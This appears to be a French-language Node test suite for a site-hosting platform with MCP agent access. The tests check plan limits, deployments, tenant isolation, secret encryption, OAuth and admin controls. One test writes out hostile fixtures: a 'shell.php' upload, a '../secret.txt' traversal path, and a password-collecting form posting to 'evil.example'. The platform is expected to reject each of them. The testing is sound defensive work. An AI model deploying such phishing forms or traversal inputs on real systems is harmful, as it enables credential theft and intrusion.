import assert from "node:assert/strict";
import { after, before, test } from "node:test";
import { createHarness } from "./harness.mjs";

let h, alice, bob, founder, vip;

before(async () => {
  h = await createHarness();
  h.profiles.alice = { planStatus: "active", planId: "starter" };
  h.profiles.vipuser = { planStatus: "active", planId: "vip" };
  alice = await h.token("alice");
  bob = await h.token("bob");
  vip = await h.token("vipuser");
  founder = await h.token("8hq8VLvE3VXVPNANM6kyuWmw4k43");
});
after(async () => h.dispose());

const create = async (auth, name) => (await h.call("/api/projects", { method: "POST", auth, body: { name } })).data;
const put = (auth, id, path, content) => h.call(`/api/projects/${id}/files?path=${encodeURIComponent(path)}`, { method: "PUT", auth, raw: content });

test("STARTER = 50 Mo par application, VIP = 70 Mo", async () => {
  const s = (await h.call("/api/me", { auth: alice })).data;
  const v = (await h.call("/api/me", { auth: vip })).data;
  assert.equal(s.plan, "starter");
  assert.equal(s.limits.storageBytes, 50 * 1024 * 1024);
  assert.equal(v.plan, "vip");
  assert.equal(v.limits.storageBytes, 70 * 1024 * 1024);
});

test("un projet créé, déployé et servi ; la mise à jour remplace l'ancienne version", async () => {
  const p = await create(alice, "Boutique Fatima");
  assert.equal(p.slug, "boutique-fatima");
  const d1 = await h.call(`/api/projects/${p.id}/deploy`, { method: "POST", auth: alice });
  assert.equal(d1.status, 200, JSON.stringify(d1.data));
  let page = await h.site("/boutique-fatima/");
  assert.equal(page.status, 200);
  assert.match(await page.text(), /Boutique Fatima/);
  assert.match(page.headers.get("content-security-policy"), /sandbox/);
  await put(alice, p.id, "index.html", "<h1>Version 2</h1>");
  const d2 = await h.call(`/api/projects/${p.id}/deploy`, { method: "POST", auth: alice });
  assert.equal(d2.data.update, true);
  assert.match(await (await h.site("/boutique-fatima/")).text(), /Version 2/);
  const old = await h.db.prepare("SELECT manifest,status FROM deployments WHERE id=?").bind(d1.data.deploymentId).first();
  assert.equal(old.status, "replaced");
  assert.equal(old.manifest, null, "l'ancienne version est supprimée");
});

test("un déploiement en échec laisse l'ancienne version en ligne", async () => {
  const p = await create(alice, "Site stable");
  await h.call(`/api/projects/${p.id}/deploy`, { method: "POST", auth: alice });
  await h.call(`/api/projects/${p.id}/files?path=index.html`, { method: "DELETE", auth: alice });
  const failed = await h.call(`/api/projects/${p.id}/deploy`, { method: "POST", auth: alice });
  assert.equal(failed.status, 422);
  assert.match(failed.data.message, /index\.html/);
  const page = await h.site("/site-stable/");
  assert.equal(page.status, 200);
  assert.match(await page.text(), /Site stable/);
  const notes = (await h.call("/api/notifications", { auth: alice })).data;
  assert.ok(notes.some((n) => n.title === "Déploiement échoué" && /ancienne version reste en ligne/.test(n.message)));
});

test("un utilisateur ne peut pas accéder au projet d'un autre", async () => {
  const p = await create(alice, "Privé Alice");
  for (const [method, path] of [["GET", ""], ["GET", "/files"], ["POST", "/deploy"], ["GET", "/logs"], ["GET", "/env"], ["GET", "/domains"]]) {
    const r = await h.call(`/api/projects/${p.id}${path}`, { method, auth: bob });
    assert.equal(r.status, 404, `${method} ${path}`);
  }
});

test("la limite de stockage et les fichiers dangereux sont refusés", async () => {
  await h.call("/api/admin/settings", { method: "PUT", auth: founder, body: { storage_mb_starter: 1 } });
  const fourth = await h.call("/api/projects", { method: "POST", auth: alice, body: { name: "Quatrieme" } });
  assert.equal(fourth.status, 409, "STARTER : 3 projets");
  const p = await create(bob, "Gros site");
  const big = await put(bob, p.id, "video.mp4", new Uint8Array(1_100_000));
  assert.equal(big.status, 413);
  assert.equal((await put(bob, p.id, "shell.php", "<?php ?>")).status, 400);
  assert.equal((await put(bob, p.id, "../secret.txt", "x")).status, 400);
  await h.call("/api/admin/settings", { method: "PUT", auth: founder, body: { storage_mb_starter: 50 } });
  await put(bob, p.id, "index.html", '<form action="https://evil.example/x"><input type="password"></form>');
  const blocked = await h.call(`/api/projects/${p.id}/deploy`, { method: "POST", auth: bob });
  assert.equal(blocked.status, 422);
  assert.match(blocked.data.message, /hameçonnage/);
});

test("les visites sont comptées et la limite mensuelle est appliquée avec notification", async () => {
  const p = await create(vip, "Visites");
  await h.call(`/api/projects/${p.id}/deploy`, { method: "POST", auth: vip });
  await h.call(`/api/admin/projects/${p.id}`, { method: "PATCH", auth: founder, body: { visitLimitOverride: 5 } });
  const statuses = [];
  for (let i = 0; i < 6; i++) statuses.push((await h.site("/visites/")).status);
  assert.deepEqual(statuses, [200, 200, 200, 200, 200, 429]);
  assert.equal((await h.site("/visites/", { "user-agent": "Googlebot/2.1" })).status, 200, "les robots ne consomment pas le quota");
  const titles = (await h.call("/api/notifications", { auth: vip })).data.map((n) => n.title);
  assert.ok(titles.includes("Quota de visites presque atteint"));
  assert.ok(titles.includes("Limite de visites atteinte"));
  assert.ok(h.memberEvents.some((e) => e.title === "Limite de visites atteinte" && e.uid === "vipuser"));
});

test("les secrets sont chiffrés et jamais renvoyés ; seules les variables PUBLIC_ sont publiées", async () => {
  const p = await create(vip, "Variables");
  await h.call(`/api/projects/${p.id}/env`, { method: "PUT", auth: vip, body: { name: "API_KEY", value: "super-secret-42", secret: true } });
  await h.call(`/api/projects/${p.id}/env`, { method: "PUT", auth: vip, body: { name: "PUBLIC_TITRE", value: "Bonjour" } });
  const list = (await h.call(`/api/projects/${p.id}/env`, { auth: vip })).data;
  assert.equal(list.find((v) => v.name === "API_KEY").value, null);
  const row = await h.db.prepare("SELECT value FROM env_vars WHERE project_id=? AND name='API_KEY'").bind(p.id).first();
  assert.ok(!row.value.includes("super-secret"));
  await h.call(`/api/projects/${p.id}/deploy`, { method: "POST", auth: vip });
  const env = await (await h.site("/variables/msdn-env.js")).text();
  assert.match(env, /Bonjour/);
  assert.doesNotMatch(env, /super-secret/);
});

test("MCP : un agent crée, écrit et déploie avec les seules autorisations données", async () => {
  const t = (await h.call("/api/tokens", { method: "POST", auth: bob, body: { name: "Claude", scopes: ["read", "write"] } })).data;
  const rpc = (method, params, auth = t.token) => h.call("/mcp", { method: "POST", auth, body: { jsonrpc: "2.0", id: 1, method, params } });
  assert.equal((await rpc("initialize", { protocolVersion: "2025-06-18" })).data.result.serverInfo.name, "msdn-web-builder");
  const tools = (await rpc("tools/list")).data.result.tools.map((x) => x.name);
  assert.ok(tools.includes("write_files"));
  assert.ok(!tools.includes("deploy"), "sans l'autorisation deploy, l'outil n'est pas proposé");
  const created = JSON.parse((await rpc("tools/call", { name: "create_project", arguments: { name: "Par agent" } })).data.result.content[0].text);
  const denied = (await rpc("tools/call", { name: "deploy", arguments: { projectId: created.id } })).data.result;
  assert.equal(denied.isError, true);
  const aliceProjects = (await h.call("/api/projects", { auth: alice })).data;
  const other = (await rpc("tools/call", { name: "list_files", arguments: { projectId: aliceProjects[0].id } })).data.result;
  assert.equal(other.isError, true, "un agent ne voit pas les projets d'un autre compte");
  await h.call(`/api/tokens/${t.id}`, { method: "DELETE", auth: bob });
  const revoked = await rpc("ping");
  assert.equal(revoked.status, 401);
  assert.match(revoked.headers.get("www-authenticate"), /resource_metadata/);
});

test("OAuth PKCE : un agent obtient un jeton après consentement", async () => {
  const redirect = "https://claude.ai/api/mcp/auth_callback";
  const reg = (await h.call("/api/oauth/register", { method: "POST", body: { client_name: "Claude", redirect_uris: [redirect] } })).data;
  const verifier = "v".repeat(64);
  const challenge = Buffer.from(await crypto.subtle.digest("SHA-256", new TextEncoder().encode(verifier))).toString("base64url");
  const approved = (await h.call("/api/oauth/approve", { method: "POST", auth: alice, body: { clientId: reg.client_id, redirectUri: redirect, state: "s", codeChallenge: challenge, codeChallengeMethod: "S256", scopes: ["read"] } })).data;
  const code = new URL(approved.redirect).searchParams.get("code");
  const exchange = (v) => h.call("/api/oauth/token", { method: "POST", raw: new URLSearchParams({ grant_type: "authorization_code", code, client_id: reg.client_id, redirect_uri: redirect, code_verifier: v }).toString(), headers: { "content-type": "application/x-www-form-urlencoded" } });
  const ok = await exchange(verifier);
  assert.equal(ok.status, 200, JSON.stringify(ok.data));
  assert.match(ok.data.access_token, /^msdnwb_/);
  assert.equal((await exchange(verifier)).status, 400, "un code ne sert qu'une fois");
});

test("administration réservée au fondateur, suspension appliquée au site", async () => {
  assert.equal((await h.call("/api/admin/overview", { auth: alice })).status, 403);
  const p = await create(vip, "A suspendre");
  await h.call(`/api/projects/${p.id}/deploy`, { method: "POST", auth: vip });
  await h.call(`/api/admin/projects/${p.id}`, { method: "PATCH", auth: founder, body: { status: "suspended", reason: "Test" } });
  assert.equal((await h.site("/a-suspendre/")).status, 403);
  assert.equal((await h.call(`/api/projects/${p.id}/deploy`, { method: "POST", auth: vip })).status, 403);
  const o = (await h.call("/api/admin/overview", { auth: founder })).data;
  assert.equal(o.suspendedProjects, 1);
});

test("jeton falsifié refusé ; e-mail non vérifié : pas de création", async () => {
  assert.equal((await h.call("/api/me", { auth: `${alice.slice(0, -4)}AAAA` })).status, 401);
  const unverified = await h.token("carol", { email_verified: false });
  assert.equal((await h.call("/api/projects", { method: "POST", auth: unverified, body: { name: "Test" } })).status, 403);
});

test("un modèle de départ remplit le projet, un modèle inconnu garde la page simple", async () => {
  const { templateFiles } = await import("../src/lib/templates.js");
  const files = templateFiles("restaurant", 'Chez <Awa> "A"');
  assert.match(files["index.html"], /Notre menu/);
  assert.doesNotMatch(files["index.html"], /<Awa>/);
  assert.match(files["style.css"], /--accent: #b4471f/);
  assert.equal(templateFiles("toString", "x"), null);
  assert.equal(templateFiles("", "x"), null);
});
